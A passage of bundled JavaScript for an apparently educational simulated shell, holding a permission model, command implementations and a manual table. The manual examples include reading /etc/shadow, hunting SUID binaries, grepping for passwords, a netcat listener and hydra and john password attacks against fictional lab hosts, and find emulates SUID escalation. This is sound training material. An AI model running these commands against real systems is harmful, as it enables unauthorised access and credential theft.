      return out.sort((a, b) => a.replace(/^\./, "").localeCompare(b.replace(/^\./, "")));
    }
    walk(p) {
      const pre = p === "/" ? "/" : p + "/";
      return [...this.n.keys()].filter((k) => k === p || k.startsWith(pre)).sort();
    }
    rm(p) {
      for (const k of this.walk(p)) if (k !== "/") this.n.delete(k);
    }
    can(u, p, m2) {
      if (u.uid === 0) return true;
      const bit = { r: 4, w: 2, x: 1 }[m2];
      const test = (n2, b) => {
        const cls = n2.owner === u.name ? 6 : u.groups.includes(n2.group) ? 3 : 0;
        return (n2.mode >> cls & b) === b;
      };
      let d = dirname(p);
      while (d !== "/") {
        const n2 = this.n.get(d);
        if (n2 && !test(n2, 1)) return false;
        d = dirname(d);
      }
      const n = this.n.get(p);
      return n ? test(n, bit) : false;
    }
    canCreate(u, p) {
      const n = this.n.get(p);
      return n ? this.can(u, p, "w") : !!this.n.get(dirname(p)) && this.can(u, dirname(p), "w") && this.can(u, dirname(p), "x");
    }
  };
  var modeStr = (n) => {
    const m2 = n.mode;
    let s2 = n.type;
    if (s2 === "f") s2 = "-";
    for (let i = 6; i >= 0; i -= 3) {
      const b = m2 >> i & 7;
      s2 += (b & 4 ? "r" : "-") + (b & 2 ? "w" : "-") + (b & 1 ? "x" : "-");
    }
    if (m2 & 2048) s2 = s2.slice(0, 3) + (m2 & 64 ? "s" : "S") + s2.slice(4);
    if (m2 & 512) s2 = s2.slice(0, 9) + (m2 & 1 ? "t" : "T");
    return s2;
  };

  // src/engine/man.js
  var m = (g, d, u, e, o) => ({ g, d, u, e, o });
  var MAN = {
    ls: m("Files", "list files in a folder", "ls [-l] [-a] [folder]", ["ls -la ~", "ls /etc"], ["-l  long format with owner and permissions", "-a  include hidden files (names starting with a dot)", "-t  newest first"]),
    cd: m("Files", "change folder", "cd [folder]", ["cd /var/log", "cd ..", "cd ~"]),
    pwd: m("Files", "print the current folder", "pwd", ["pwd"]),
    cat: m("Files", "print a file", "cat file...", ["cat /etc/passwd", "cat -n script.sh"]),
    cp: m("Files", "copy files", "cp [-r] source target", ["cp config.txt config.bak"]),
    mv: m("Files", "move or rename", "mv source target", ["mv a.txt b.txt"]),
    rm: m("Files", "delete files", "rm [-r] file...", ["rm /tmp/old.txt"]),
    mkdir: m("Files", "make a folder", "mkdir name", ["mkdir loot"]),
    touch: m("Files", "create an empty file", "touch file", ["touch notes.txt"]),
    nano: m("Files", "open a file in the editor window", "nano file", ["sudo nano /etc/ssh/sshd_config"]),
    stat: m("Files", "show details of a file", "stat file", ["stat /etc/shadow"]),
    file: m("Files", "guess what kind of file this is", "file name", ["file invoice.pdf"]),
    diff: m("Files", "compare two files", "diff a b", ["diff good.conf bad.conf"]),
    find: m("Files", "search for files by name, type or permission", "find [folder] [tests]", ['find / -name "*.bak" 2>/dev/null', "find / -perm -4000 2>/dev/null", "find /tmp -mmin -30"], ["-name PATTERN   match the file name", "-perm -4000     SUID programs, which run as their owner", "-writable       files you can change", "-mmin -30       changed in the last 30 minutes", "-exec CMD {} \\; run a command on each result"]),
    chmod: m("Files", "change permissions", "chmod MODE file", ["chmod 600 id_ed25519", "chmod +x scan.sh", "chmod o-w backup.sh"], ["r=4 w=2 x=1, in the order owner, group, others", "600 = only the owner can read and write"]),
    chown: m("Files", "change the owner", "chown user file", ["sudo chown root /opt/backup.sh"]),
    grep: m("Text", "keep only the lines that match", "grep [-i] [-v] [-c] [-r] PATTERN [file]", ['grep "Failed password" /var/log/auth.log', "grep -r password /var/www 2>/dev/null"], ["-i  ignore case", "-v  lines that do NOT match", "-c  count the matches", "-r  search a whole folder", '-E  extended patterns, so | means "or"']),
    awk: m("Text", "pick columns out of text", "awk '{print $1}' [file]", ["awk '{print $1}' access.log", "awk -F: '{print $1,$7}' /etc/passwd"], ["$1, $2 ...  the first, second ... column", "$NF         the last column", '-F:         split on ":" instead of spaces']),
    sed: m("Text", "edit text by pattern", "sed [-i] 's/old/new/' [file]", ["sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config"], ["-i  change the file itself"]),
    sort: m("Text", "sort lines", "sort [-n] [-r]", ["sort -rn counts.txt"]),
    uniq: m("Text", "collapse repeated lines", "uniq [-c]", ["sort ips.txt | uniq -c"], ["-c  count each one. Sort first: uniq only sees neighbours"]),
    cut: m("Text", "cut out columns", "cut -d: -f1 file", ["cut -d: -f1 /etc/passwd"]),
    tr: m("Text", "swap characters", "tr 'a-z' 'A-Z'", ["echo hello | tr 'a-z' 'A-Z'"]),
    wc: m("Text", "count lines, words, characters", "wc [-l]", ["wc -l auth.log"]),
    head: m("Text", "first lines", "head [-n 10] file", ["head -5 access.log"]),
    tail: m("Text", "last lines, or follow a growing file", "tail [-n 10] [-f] file", ["tail -f /var/log/auth.log"]),
    strings: m("Text", "readable text inside a binary", "strings file", ["strings suspicious.bin"]),
    xxd: m("Text", "hex view of a file", "xxd file", ["xxd -l 64 file.bin"]),
    tee: m("Text", "write to a file and the screen", "command | tee file", ['echo "rule" | sudo tee -a file.conf']),
    echo: m("Text", "print text", "echo text", ['echo "hello" > note.txt']),
    whoami: m("Identity", "print your user name", "whoami", ["whoami"]),
    id: m("Identity", "print your user and groups", "id [user]", ["id", "id deploy"]),
    sudo: m("Identity", "run a command as root", "sudo command", ["sudo -l", "sudo cat /etc/shadow"], ["-l  list what you are allowed to run", "-i  open a root shell"]),
    su: m("Identity", "switch user", "su [-] user", ["su - alice"]),
    passwd: m("Identity", "change a password", "passwd [user]", ["sudo passwd deploy"]),
    usermod: m("Identity", "change a user", "usermod [-L|-U] user", ["sudo usermod -L mira"], ["-L  lock the password", "-s /usr/sbin/nologin  remove shell access"]),
    userdel: m("Identity", "delete a user", "userdel [-r] user", ["sudo userdel -r support"]),
    who: m("Identity", "who is logged in", "who", ["who"]),
    last: m("Identity", "recent logins", "last", ["last"]),
    ps: m("System", "list processes", "ps aux", ["ps aux", "ps aux | grep bash"]),
    kill: m("System", "stop a process by number", "kill PID", ["sudo kill 4312"]),
    pkill: m("System", "stop processes by name or user", "pkill name | pkill -u user", ["sudo pkill -u mallory"]),
    ss: m("System", "show sockets and connections", "ss -tulpn | ss -tnp", ["ss -tulpn", "ss -tnp"], ["-l  listening sockets", "-p  which process owns it"]),
    systemctl: m("System", "control services", "systemctl status|restart|stop NAME", ["systemctl", "sudo systemctl restart ssh"]),
    journalctl: m("System", "read the system journal", "journalctl [-u service]", ["sudo journalctl -u ssh -n 20"]),
    crontab: m("System", "scheduled jobs of a user", "crontab -l | -r", ["sudo crontab -u www-data -l"]),
    ip: m("Network", "show addresses and routes", "ip a | ip r", ["ip a", "ip r"]),
    ping: m("Network", "is this host answering?", "ping [-c 3] host", ["ping -c 3 web01"]),
    dig: m("Network", "ask DNS", "dig name [TYPE]", ["dig shop.tayri.lab", "dig tayri.lab MX"]),
    whois: m("Network", "who registered a name", "whois domain", ["whois tayri.lab"]),
    curl: m("Network", "fetch a web page or call an API", "curl [-i] [-d data] URL", ["curl -i http://shop.tayri.lab/", "curl -d 'user=a&pass=b' http://shop.tayri.lab/login"], ["-i  show the response headers", "-d  send form data", "-b  send a cookie", "-H  add a header", "-L  follow redirects"]),
    ssh: m("Network", "log in to another machine", "ssh [-i key] user@host", ["ssh deploy@web01", "ssh -i id_ed25519 mira@files01"]),
    scp: m("Network", "copy files over ssh", "scp user@host:/path .", ["scp deploy@web01:/etc/hosts ."]),
    nc: m("Network", "raw network connections", "nc -lvnp PORT | nc -zv HOST PORT", ["nc -lvnp 4444", "nc -zv web01 22"], ["-l  listen for a connection", "-z  only test the port"]),
    tcpdump: m("Network", "watch packets", "tcpdump [-A] [port N]", ["sudo tcpdump -A port 80"]),
    python3: m("Network", "a quick web server", "python3 -m http.server PORT", ["python3 -m http.server 8000"]),
    nmap: m("Attack", "find hosts, open ports and versions", "nmap [options] target", ["nmap -sV web01", "nmap -sn 10.10.10.0/24", "nmap -p- 10.10.10.20"], ["-sn   only find live hosts", "-sV   ask each port what software it runs", "-p-   all 65535 ports (-p 22,80 for a few)", "-sS   half-open SYN scan (needs sudo)", "-T2   slower and quieter, -T4 faster and louder"]),
    gobuster: m("Attack", "guess hidden web paths", "gobuster dir -u URL -w WORDLIST", ["gobuster dir -u http://shop.tayri.lab -w /usr/share/wordlists/dirs.txt"]),
    hydra: m("Attack", "try many passwords against a login", "hydra -l USER -P WORDLIST ssh://HOST", ["hydra -l deploy -P /usr/share/wordlists/common.txt ssh://web01"]),
    john: m("Attack", "crack password hashes offline", "john --wordlist=FILE [--format=raw-md5] HASHES", ["john --wordlist=/usr/share/wordlists/common.txt hashes.txt", "john --show hashes.txt"]),
    hashcat: m("Attack", "crack hashes by mode number", "hashcat -m 0 -a 0 HASHES WORDLIST", ["hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/common.txt"]),
    hashid: m("Attack", "identify a hash type", "hashid HASH", ["hashid 5f4dcc3b5aa765d61d8327deb882cf99"]),
    submit: m("Attack", "hand in a flag you found", "submit FLAG{...}", ["submit FLAG{example}"]),
    newip: m("Attack", "move to another lab address after a block", "newip", ["newip"]),
    ufw: m("Defense", "simple firewall", "ufw allow|deny|insert|status|enable", ["sudo ufw status", "sudo ufw default deny incoming", "sudo ufw allow 443", "sudo ufw insert 1 deny from 203.0.113.66"], ["Rules are read top to bottom and the first match wins"]),
    "fail2ban-client": m("Defense", "see and manage automatic bans", "fail2ban-client status sshd", ["sudo fail2ban-client status sshd"]),
    isolate: m("Defense", "cut a host off from the network", "isolate HOST [off]", ["sudo isolate ws07", "sudo isolate ws07 off"]),
    base64: m("Crypto", "encode or decode base64", "base64 [-d] [file]", ["echo aGk= | base64 -d"]),
    md5sum: m("Crypto", "MD5 fingerprint (broken, for old files only)", "md5sum file", ["md5sum a.txt"]),
    sha256sum: m("Crypto", "SHA-256 fingerprint", "sha256sum file | sha256sum -c list", ["sha256sum update.bin", "sha256sum -c SHA256SUMS"]),
    openssl: m("Crypto", "encryption toolkit", "openssl enc -aes-256-cbc -pbkdf2 -a -in F -out F", ["openssl enc -aes-256-cbc -pbkdf2 -a -in secret.txt -out secret.enc", "openssl enc -d -aes-256-cbc -pbkdf2 -a -in secret.enc", "openssl rand -hex 16"]),
    man: m("Help", "read the manual", "man command", ["man nmap"]),
    help: m("Help", "list the commands here", "help", ["help"]),
    history: m("Help", "commands you typed", "history", ["history"]),
    clear: m("Help", "clear the screen", "clear", ["clear"]),
    exit: m("Help", "leave this shell or machine", "exit", ["exit"]),
    neofetch: m("Help", "system summary", "neofetch", ["neofetch"])
  };

  // src/engine/commands.js
  var COMMANDS = {};
  var def = (names2, run, o = {}) => names2.split(" ").forEach((n) => {
    COMMANDS[n] = { run, ...o };
  });
  var E = (m2, code) => new ShErr(m2, code);
  function opt(args, val = "") {
    const V = new Set(val.split(" ")), f = {}, _ = [];
    for (let i = 0; i < args.length; i++) {
      const a = args[i];
      if (a === "--") {
        _.push(...args.slice(i + 1));
        break;
      }
      if (a.startsWith("--")) {
        const [k, v] = a.slice(2).split(/=(.*)/s);
        f[k] = v ?? (V.has(k) ? args[++i] : true);
      } else if (a.length > 1 && a[0] === "-") {
        if (V.has(a.slice(1))) {
          f[a.slice(1)] = args[++i];
          continue;
        }
        for (let j = 1; j < a.length; j++) {
          if (V.has(a[j])) {
            f[a[j]] = a.slice(j + 1) || args[++i];
            break;
          }
          f[a[j]] = true;
        }
      } else _.push(a);
    }
    return { f, _ };
  }
  var lines = (s2) => {
    const a = s2.split("\n");
    if (a[a.length - 1] === "") a.pop();
    return a;
  };
  var bre = (s2) => s2.replace(/\\([|+?(){}])|([|+?(){}])/g, (_, a, b) => a ? a : "\\" + b);
  var rx = (s2, fl) => {
    try {
      return new RegExp(s2.replace(/\[\[:digit:\]\]/g, "\\d").replace(/\[\[:space:\]\]/g, "\\s").replace(/\[\[:alpha:\]\]/g, "[A-Za-z]"), fl);
    } catch {
      throw E(`invalid regular expression: ${s2}`);
    }
  };
  def("cd", (x) => {
    const p = x.args[0] === "-" ? x.sh.f.old || x.sh.f.cwd : x.path(x.args[0] || "~"), n = x.fs.get(p);
    if (!n) throw E(`bash: cd: ${x.args[0]}: No such file or directory`);
    if (n.type !== "d") throw E(`bash: cd: ${x.args[0]}: Not a directory`);
    if (!x.fs.can(x.u, p, "x")) throw E(`bash: cd: ${x.args[0]}: Permission denied`);
    x.sh.f.old = x.sh.f.cwd;
    x.sh.f.cwd = p;
  }, { builtin: 1 });
  def("pwd", (x) => x.out(x.sh.f.cwd + "\n"), { builtin: 1 });
  def("echo", (x) => {
    let a = x.args, n = false, e = false;
    while (/^-[ne]+$/.test(a[0] || "")) {
      n ||= a[0].includes("n");
      e ||= a[0].includes("e");
      a = a.slice(1);
    }
    let s2 = a.join(" ");
    if (e) s2 = s2.replace(/\\n/g, "\n").replace(/\\t/g, "	");
    x.out(s2 + (n ? "" : "\n"));
  }, { builtin: 1 });
  def("printf", (x) => {
    let [fmt, ...a] = x.args;
    if (fmt == null) throw E("printf: usage: printf format [arguments]");
    fmt = fmt.replace(/\\n/g, "\n").replace(/\\t/g, "	");
    let i = 0;
    x.out(fmt.replace(/%%|%[-0-9.]*[sdxi]/g, (m2) => {
      if (m2 === "%%") return "%";
      const v = a[i++] ?? "";
      return /[dxi]$/.test(m2) ? m2.endsWith("x") ? (parseInt(v) || 0).toString(16) : String(parseInt(v) || 0) : v;
    }));
  }, { builtin: 1 });
  def("export", (x) => {
    for (const a of x.args) {
      const [k, v] = a.split(/=(.*)/s);
      x.sh.f.env[k] = v ?? "";
    }
  }, { builtin: 1 });
  def("env", (x) => x.out(Object.entries(x.sh.f.env).map((e) => e.join("=")).join("\n") + "\n"), { builtin: 1 });
  def("history", (x) => x.out(x.sh.hist.map((l, i) => `${lpad(i + 1, 5)}  ${l}`).join("\n") + "\n"), { builtin: 1 });
  def("exit logout", (x) => {
    if (x.sh.frames.length > 1) {
      const f = x.sh.frames.pop();
      if (f.pid) {
        f.h.procs = f.h.procs.filter((p) => p.pid !== f.pid);
        f.h.conns = f.h.conns.filter((k) => k.pid !== f.pid);
        f.h.sessions = f.h.sessions.filter((k) => k.pid !== f.pid);
      }
      if (f.via === "ssh") x.out(`logout
Connection to ${f.h.name} closed.
`);
    } else x.out(c.dim("This is your base shell. Close the window to end it.\n"));
  }, { builtin: 1 });
  def("clear", (x) => x.io.clear?.(), { builtin: 1 });
  def("true", () => 0, { builtin: 1 });
  def("false", () => 1, { builtin: 1 });
  def("type which", (x) => {
    let r = 0;
    for (const a of x.args) {
      if (COMMANDS[a]?.builtin) x.out(`${a}: shell builtin
`);
      else if (x.fs.get("/usr/bin/" + a)) x.out(`/usr/bin/${a}
`);
      else {
        x.err(`${a} not found
`);
        r = 1;
      }
    }
    return r;
  }, { builtin: 1 });
  def("for while if function", () => {
    throw E("bash: loops and conditionals are not part of this simulated shell. Pipes, &&, ||, ; and $( ) work.", 2);
  }, { builtin: 1 });
  def("help", (x) => {
    const g = {};
    for (const [k, v] of Object.entries(MAN)) if (COMMANDS[k] && (COMMANDS[k].builtin || x.fs.get("/usr/bin/" + k))) (g[v.g] ??= []).push(k);
    x.out("Commands on this machine. " + c.dim('Use "man <command>" for usage and examples.') + "\n\n");
    for (const [k, v] of Object.entries(g)) x.out(`${c.blue(pad(k, 14))}${v.sort().join("  ")}
`);
  }, { builtin: 1 });
  def("man", (x) => {
    const m2 = MAN[x.args[0]];
    if (!m2) throw E(x.args[0] ? `No manual entry for ${x.args[0]}` : "What manual page do you want? Try: man nmap", 16);
    x.out(`${c.bold("NAME")}
    ${x.args[0]} - ${m2.d}

${c.bold("USAGE")}
    ${m2.u}

${m2.o ? `${c.bold("OPTIONS")}
${m2.o.map((l) => "    " + l).join("\n")}

` : ""}${c.bold("EXAMPLES")}
${m2.e.map((l) => "    " + c.cyan(l)).join("\n")}
`);
  }, { builtin: 1 });
  def("ls", (x) => {
    const { f, _ } = opt(x.args), multi = _.length > 1;
    let rc = 0;
    for (const a of _.length ? _ : ["."]) {
      const p = x.path(a), n = x.fs.get(p);
      if (!n) {
        x.err(`ls: cannot access '${a}': No such file or directory
`);
        rc = 2;
        continue;
      }
      let rows2;
      if (n.type === "d" && !f.d) {
        if (!x.fs.can(x.u, p, "r")) {
          x.err(`ls: cannot open directory '${a}': Permission denied
`);
          rc = 2;
          continue;
        }
        rows2 = x.fs.list(p).filter((k) => f.a || f.A || k[0] !== ".").map((k) => [k, x.fs.get((p === "/" ? "" : p) + "/" + k)]);
        if (f.a) rows2.unshift([".", n], ["..", x.fs.get(dirname(p)) || n]);
      } else rows2 = [[a, n]];
      if (f.t) rows2.sort((q, r) => r[1].mtime - q[1].mtime);
      const col2 = ([k, m2]) => m2.type === "d" ? c.blue(k) : m2.mode & 2048 ? c.red(k) : m2.mode & 73 ? c.green(k) : k;
      if (multi && n.type === "d") x.out(`${a}:
`);
      if (f.l) {
        if (n.type === "d") x.out(`total ${rows2.length * 4}
`);
        const w = Math.max(4, ...rows2.map((r) => String((r[1].content || "").length).length));
        for (const r of rows2) x.out(`${modeStr(r[1])} 1 ${pad(r[1].owner, 8)} ${pad(r[1].group, 8)} ${lpad(r[1].type === "d" ? 4096 : r[1].content.length, w)} ${lsDate(r[1].mtime)} ${col2(r)}
`);
      } else if (rows2.length) x.out(rows2.map(col2).join(x.tty && !f[1] ? "  " : "\n") + "\n");
    }
    return rc;
  });
  def("cat", (x) => {
    if (!x.args.length) return x.out(x.stdin ?? "");
    const { f, _ } = opt(x.args);
    let rc = 0;
    for (const a of _) {
      try {
        let s2 = x.read(a);
        if (f.n) s2 = lines(s2).map((l, i) => `${lpad(i + 1, 6)}  ${l}`).join("\n") + "\n";
        x.out(s2.endsWith("\n") || !s2 || !x.tty ? s2 : s2 + "\n");
      } catch (e) {
        x.err(e.message + "\n");
        rc = 1;
      }
    }
    return rc;
  });
  def("less more", (x) => x.out(x.input(x.args)));
  def("head", (x) => {
    const { f, _ } = opt(x.args.map((a) => a.replace(/^-(\d+)$/, "-n$1")), "n");
    x.out(lines(x.input(_)).slice(0, +(f.n || 10)).join("\n") + "\n");
  });
  def("tail", async (x) => {
    const { f, _ } = opt(x.args.map((a) => a.replace(/^-(\d+)$/, "-n$1").replace(/^-(\d+)f$/, "-n$1")), "n");
    const n = String(f.n || 10);
    const L = lines(x.input(_));
    const s2 = n[0] === "+" ? L.slice(+n - 1) : L.slice(-n);
    if (s2.length) x.out(s2.join("\n") + "\n");
    if ((f.f || f.F) && _.length) {
      const p = x.path(_[0]);
      let at = x.fs.read(p).length;
      for (; ; ) {
        await x.sleep(300);
        const t2 = x.fs.read(p);
        if (t2.length > at) x.out(t2.slice(at));
        at = t2.length;
      }
    }
  });
  def("grep egrep", (x) => {
    const { f, _ } = opt(x.args, "e A B m");
    let pat = f.e ?? _.shift();
    if (pat == null) throw E("usage: grep [OPTION]... PATTERN [FILE]...", 2);
    if (f.F) pat = pat.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
    else if (!f.E && !f.P && x.name !== "egrep") pat = bre(pat);
    if (f.w) pat = `\\b(?:${pat})\\b`;
    const re = rx(pat, "g" + (f.i ? "i" : ""));
    let files = _;
    if (f.r || f.R) files = (_.length ? _ : ["."]).flatMap((d) => x.fs.walk(x.path(d)).filter((p) => x.fs.get(p).type === "f" && x.fs.can(x.u, p, "r")));
    let hit = 0;
    const multi = (files.length > 1 || f.r) && !f.h;
    const go = (name, text) => {
      const L = lines(text);
      let n = 0, until = -1;
      L.forEach((l, i) => {
        re.lastIndex = 0;
        const ok = re.test(l) !== !!f.v;
        if (ok) {
          n++;
          hit++;
          until = i + +(f.A || 0);
        }
        if (f.c || f.l || f.q || !ok && i > until) return;
        const pre = (multi ? c.magenta(name) + ":" : "") + (f.n ? c.green(i + 1) + ":" : "");
        if (f.o && !f.v) {
          for (const m2 of l.matchAll(re)) x.out(pre + m2[0] + "\n");
        } else x.out(pre + (f.v || !x.tty ? l : l.replace(re, (m2) => m2 && c.red(m2))) + "\n");
      });
      if (f.c) x.out((multi ? name + ":" : "") + n + "\n");
      if (f.l && n) x.out(name + "\n");
    };
    if (!files.length) go("(stdin)", x.stdin ?? "");
    for (const p of files) {
      try {
        go(p, x.read(p));
      } catch (e) {
        x.err(e.message + "\n");
      }
    }
    return hit ? 0 : 1;
  });
  def("find", async (x) => {
    const a = [...x.args], roots = [];
    while (a.length && a[0][0] !== "-") roots.push(a.shift());
    const T = [];
    let exec = null, del = false;
    while (a.length) {
      const k = a.shift();
      if (k === "-name" || k === "-iname") {
        const re = new RegExp("^" + a.shift().replace(/[.+^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".") + "$", k === "-iname" ? "i" : "");
        T.push((p) => re.test(basename(p)));
      } else if (k === "-type") {
        const t2 = a.shift();
        T.push((p, n) => n.type === t2);
      } else if (k === "-user") {
        const t2 = a.shift();
        T.push((p, n) => n.owner === t2);
      } else if (k === "-perm") {
        const t2 = a.shift(), all = /^[-/]/.test(t2), s2 = t2.replace(/^[-/]/, "");
        const m2 = /^[0-7]+$/.test(s2) ? parseInt(s2, 8) : /u[=+]s/.test(s2) ? 2048 : /o[=+]w/.test(s2) ? 2 : 0;
        T.push((p, n) => all ? (n.mode & m2) === m2 : n.mode === m2);
      } else if (k === "-writable") T.push((p) => x.fs.can(x.u, p, "w"));
      else if (k === "-readable") T.push((p) => x.fs.can(x.u, p, "r"));
      else if (k === "-mmin") {
        const t2 = +a.shift().replace("-", "");
        T.push((p, n) => Date.now() - n.mtime < t2 * 6e4);
      } else if (k === "-mtime") {
        const t2 = +a.shift().replace("-", "");
        T.push((p, n) => Date.now() - n.mtime < t2 * 864e5);
      } else if (k === "-delete") del = true;
      else if (k === "-exec") {
        exec = [];
        while (a.length && a[0] !== ";" && a[0] !== "+") exec.push(a.shift());
        a.shift();
      } else if (k === "-quit" || k === "-print" || k === "-ls") continue;
      else if (k === "-maxdepth") a.shift();
      else throw E(`find: unknown predicate \`${k}'`);
    }
    let rc = 0;
    for (const r of roots.length ? roots : ["."]) {
      const base = x.path(r);
      if (!x.fs.get(base)) {
        x.err(`find: '${r}': No such file or directory
`);
        rc = 1;
        continue;
      }
      const blocked = [];
      for (const p of x.fs.walk(base)) {
        if (blocked.some((b) => p.startsWith(b + "/"))) continue;
        const n = x.fs.get(p);
        if (!n) continue;
        const show = r + p.slice(base.length) || r;
        if (n.type === "d" && !(x.fs.can(x.u, p, "r") && x.fs.can(x.u, p, "x"))) {
          blocked.push(p);
          x.err(`find: '${show.replace("//", "/")}': Permission denied
`);
        }
        if (!T.every((t2) => t2(p, n))) continue;
        if (exec) {
          const d = x.sh.frames.length;
          await x.call(exec.map((e) => e.replace("{}", p)), x.u.suid && exec.includes("-p") ? x.u.suid : x.u);
          if (x.sh.frames.length > d) return 0;
        } else if (del) x.fs.rm(p);
        else x.out(show.replace("//", "/") + "\n");
      }
    }
    return rc;
  });
  def("wc", (x) => {
    const { f, _ } = opt(x.args), s2 = x.input(_), a = [];
    const all = !(f.l || f.w || f.c);
    if (f.l || all) a.push(lines(s2).length);
    if (f.w || all) a.push(s2.split(/\s+/).filter(Boolean).length);
    if (f.c || all) a.push(s2.length);
    x.out(a.join(" ") + (_[0] ? " " + _[0] : "") + "\n");
  });
  def("sort", (x) => {
    const { f, _ } = opt(x.args, "k t");
    let L = lines(x.input(_));
    const k = f.k ? parseInt(f.k) - 1 : null, g = (l) => k == null ? l.trim() : l.trim().split(f.t || /\s+/)[k] || "";
    L.sort((a, b) => f.n || f.h ? (parseFloat(g(a)) || 0) - (parseFloat(g(b)) || 0) : g(a) < g(b) ? -1 : g(a) > g(b) ? 1 : 0);
    if (f.r) L.reverse();
    if (f.u) L = [...new Set(L)];
    if (L.length) x.out(L.join("\n") + "\n");
  });
  def("uniq", (x) => {
    const { f, _ } = opt(x.args), R = [];
    for (const l of lines(x.input(_))) {
      const z = R[R.length - 1];
      if (z && z[0] === l) z[1]++;
      else R.push([l, 1]);
    }
    const K2 = f.d ? R.filter((r) => r[1] > 1) : R;
    if (K2.length) x.out(K2.map((r) => f.c ? `${lpad(r[1], 7)} ${r[0]}` : r[0]).join("\n") + "\n");
  });
  def("cut", (x) => {
    const { f, _ } = opt(x.args, "d f c");
    const sel = (n) => (f.f || f.c || "1").split(",").some((r) => {
      const [a, b] = r.split("-");
      return r.includes("-") ? n >= (+a || 1) && n <= (+b || 1e9) : n === +a;
    });
    x.out(lines(x.input(_)).map((l) => f.c ? [...l].filter((_2, i) => sel(i + 1)).join("") : l.split(f.d || "	").filter((_2, i) => sel(i + 1)).join(f.d || "	")).join("\n") + "\n");
  });
  def("tr", (x) => {
    const { f, _ } = opt(x.args);
    const ex = (s2) => s2.replace(/\\n/g, "\n").replace(/(.)-(.)/g, (m2, a2, b2) => {
      let o = "";
      for (let i = a2.charCodeAt(0); i <= b2.charCodeAt(0); i++) o += String.fromCharCode(i);
      return o;
    });
    const a = ex(_[0] || ""), b = ex(_[1] || "");
    x.out([...x.stdin ?? ""].map((ch) => {
      const i = a.indexOf(ch);
      return i < 0 ? ch : f.d ? "" : b[Math.min(i, b.length - 1)] ?? ch;
    }).join(""));
  });
  def("awk", (x) => {
    const { f, _ } = opt(x.args, "F");
    const prog = _.shift();
    if (!prog) throw E("usage: awk [-F sep] 'pattern {action}' [file]", 2);
    const m2 = prog.trim().match(/^(.*?)\s*(?:\{([\s\S]*)\})?$/s), cond = m2[1].trim(), act = (m2[2] ?? "print").trim();
    const val = (e, F, l) => {
      e = e.trim();
      if (/^".*"$/.test(e)) return e.slice(1, -1).replace(/\\t/g, "	");
      if (e === "$0") return l;
      if (e === "$NF") return F[F.length - 1] ?? "";
      let k;
      if (k = e.match(/^\$\(NF-(\d+)\)$/)) return F[F.length - 1 - k[1]] ?? "";
      if (k = e.match(/^\$(\d+)$/)) return F[k[1] - 1] ?? "";
      if (e === "NF") return F.length;
      if (/^\d+$/.test(e)) return +e;
      throw E(`awk: unsupported expression: ${e}`);
    };
    for (const l of lines(x.input(_))) {
      const F = f.F ? l.split(f.F) : l.trim().split(/\s+/);
      let ok = true, k;
      if (cond) {
        if (k = cond.match(/^(?:(\$\w+)\s*~\s*)?\/(.*)\/$/)) ok = rx(k[2]).test(k[1] ? val(k[1], F, l) : l);
        else if (k = cond.match(/^(\S+)\s*(==|!=|>=|<=|>|<)\s*(.+)$/)) {
          const a = val(k[1], F, l), b = val(k[3], F, l);
          ok = { "==": a == b, "!=": a != b, ">": +a > +b, "<": +a < +b, ">=": +a >= +b, "<=": +a <= +b }[k[2]];
        } else throw E(`awk: unsupported pattern: ${cond}`);
      }
      if (!ok) continue;
      const p = act.match(/^print\s*(.*?);?$/);
      if (!p) throw E("awk: only the print action is available here");
      if (!p[1]) x.out(l + "\n");
      else x.out(p[1].split(/,(?=(?:[^"]*"[^"]*")*[^"]*$)/).map((g) => g.trim().split(/\s+(?=(?:[^"]*"[^"]*")*[^"]*$)/).map((e) => val(e, F, l)).join("")).join(" ") + "\n");
    }
  });
  def("sed", (x) => {
    const { f, _ } = opt(x.args, "e");
    const prog = f.e ?? _.shift();
    if (!prog) throw E("usage: sed [-i] SCRIPT [FILE]...");
    const ere = f.E || f.r;
    const S = [];
    for (const part of prog.split(/;(?![^/]*\/[gip]*$)/)) {
      const t2 = part.trim();
      let k;
      if (k = t2.match(/^(?:\/(.+?)\/)?s(.)((?:\\.|(?!\2).)*)\2((?:\\.|(?!\2).)*)\2([gip]*)$/)) {
        const re = rx(ere ? k[3] : bre(k[3]), (k[5].includes("g") ? "g" : "") + (k[5].includes("i") ? "i" : "")), to = k[4].replace(/\$/g, "$$$$").replace(/\\(\d)/g, "$$$1").replace(/&/g, "$$&").replace(/\\(.)/g, "$1"), g = k[1] && rx(k[1]);
        S.push((l) => !g || g.test(l) ? l.replace(re, to) : l);
      } else if (k = t2.match(/^\/(.+)\/d$/)) {
        const re = rx(ere ? k[1] : bre(k[1]));
        S.push((l) => re.test(l) ? null : l);
      } else if (k = t2.match(/^(\d+)(?:,(\d+))?d$/)) S.push((l, i) => i >= +k[1] && i <= +(k[2] || k[1]) ? null : l);
      else if ((k = t2.match(/^(\d+)(?:,(\d+))?p$/)) && f.n) S.push((l, i) => i >= +k[1] && i <= +(k[2] || k[1]) ? l : null);
      else throw E(`sed: unsupported expression: ${t2}`);
    }
    const go = (s2) => lines(s2).map((l, i) => S.reduce((a, g) => a === null ? null : g(a, i + 1), l)).filter((l) => l !== null).join("\n") + "\n";
    if (f.i) for (const p of _) x.write(p, go(x.read(p)));
    else x.out(go(x.input(_)));
  });
  def("tee", (x) => {
    const { f, _ } = opt(x.args);
    for (const p of _) x.write(p, (f.a && x.fs.get(x.path(p)) ? x.read(p) : "") + (x.stdin ?? ""));
    x.out(x.stdin ?? "");
  });
  def("mkdir", (x) => {
    const { _ } = opt(x.args);
    for (const a of _) {
      const p = x.path(a);
      if (x.fs.get(p)) throw E(`mkdir: cannot create directory '${a}': File exists`);
      if (!x.fs.canCreate(x.u, p) && !x.args.includes("-p")) throw E(`mkdir: cannot create directory '${a}': Permission denied`);
      x.fs.mkdirp(p, { owner: x.u.name, group: x.u.name, mtime: Date.now() });
    }
  });
  def("touch", (x) => {
    for (const a of x.args) x.write(a, x.fs.read(x.path(a)));
  });
  def("rm rmdir", (x) => {
    const { f, _ } = opt(x.args);
    for (const a of _) {
      const p = x.path(a), n = x.fs.get(p);
      if (!n) {
        if (f.f) continue;
        throw E(`rm: cannot remove '${a}': No such file or directory`);
      }
      if (n.type === "d" && !f.r && !f.R && x.name === "rm") throw E(`rm: cannot remove '${a}': Is a directory`);
